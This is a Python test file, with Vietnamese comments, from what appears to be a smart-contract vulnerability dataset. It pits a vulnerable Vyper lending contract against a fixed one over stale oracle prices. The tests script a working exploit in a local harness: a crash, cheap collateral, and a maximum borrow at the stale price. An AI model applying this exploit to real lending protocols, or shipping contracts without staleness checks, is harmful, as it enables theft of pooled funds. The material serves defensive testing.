"""
Cặp oracle/FeedLending (.vy): dùng giá oracle cũ (stale).
Bối cảnh: oracle báo 2.000 USD/WETH lúc đầu rồi ngừng cập nhật; 1 ngày sau thị trường sập: deployer bán tháo
          42 WETH vào MiniAMM (giá spot còn ≈ 1.000); lending có 500.000 USDC; attacker có 15.000 USDC.
Kịch bản: attacker mua 10 WETH trên AMM (≈ 10.700 USDC), thế chấp, vay tối đa theo giá oracle cũ (16.000 USDC).
  Vuln : attacker có lãi ≈ 5.300 USDC (bỏ mặc tài sản thế chấp).
  Fixed: borrow revert "stale price".
"""
import boa
import pytest

from core.env import DeFiEnv  # noqa: F401
from tests.conftest import DATASET, E18, MAX_UINT, load_dev
from core.deploy import deploy

GROUP, EXT = "oracle", ".vy"
CAPITAL = 15_000 * E18


def setup_lending(name, weth, usdc):
    feed = deploy(DATASET.common_path("MockPriceFeed"), 2_000 * 10**8)
    lending = load_dev(GROUP, name + EXT, weth.address, usdc.address, feed.address)
    usdc.mint(lending.address, 500_000 * E18)
    return lending, feed


@pytest.fixture(params=["Vuln_FeedLending", "Fixed_FeedLending"])
def lending(request, weth, usdc):
    return setup_lending(request.param, weth, usdc)


def test_normal_usage(lending, weth, usdc, alice):
    """Giá mới: alice thế chấp 1 WETH → hạn mức 1.600; vay, trả nợ; oracle cập nhật giá mới thì hạn mức đổi theo."""
    lending, feed = lending
    weth.mint(alice, E18)
    with boa.env.prank(alice):
        weth.approve(lending.address, MAX_UINT)
        usdc.approve(lending.address, MAX_UINT)
        lending.depositCollateral(E18)
        assert lending.maxBorrow(alice) == 1_600 * E18
        lending.borrow(1_600 * E18)
        with boa.reverts("undercollateralized"):
            lending.borrow(1)
        lending.repay(1_600 * E18)
    boa.env.time_travel(seconds=86400)
    feed.setPrice(1_000 * 10**8)
    assert lending.maxBorrow(alice) == 800 * E18


def crash_and_borrow(lending, weth, usdc, amm, deployer, attacker):
    boa.env.time_travel(seconds=86400)                       # oracle không cập nhật nữa
    weth.mint(deployer, 42 * E18)
    weth.approve(amm.address, MAX_UINT)
    amm.swap(weth.address, 42 * E18, 0)                      # thị trường sập
    usdc.mint(attacker, CAPITAL)
    with boa.env.prank(attacker):
        usdc.approve(amm.address, MAX_UINT)
        bought = 0
        while bought < 10 * E18:                             # mua 10 WETH giá thị trường
            bought += amm.swap(usdc.address, 1_000 * E18, 0)
        weth.approve(lending.address, MAX_UINT)
        lending.depositCollateral(bought)
        lending.borrow(lending.maxBorrow(attacker))
    return usdc.balanceOf(attacker) - CAPITAL


def test_exploit_vuln(weth, usdc, amm, deployer, attacker):
    lending, _ = setup_lending("Vuln_FeedLending", weth, usdc)
    profit = crash_and_borrow(lending, weth, usdc, amm, deployer, attacker)
    assert profit > 4_000 * E18


def test_exploit_fixed(weth, usdc, amm, deployer, attacker):
    lending, _ = setup_lending("Fixed_FeedLending", weth, usdc)
    with boa.reverts("stale price"):
        crash_and_borrow(lending, weth, usdc, amm, deployer, attacker)
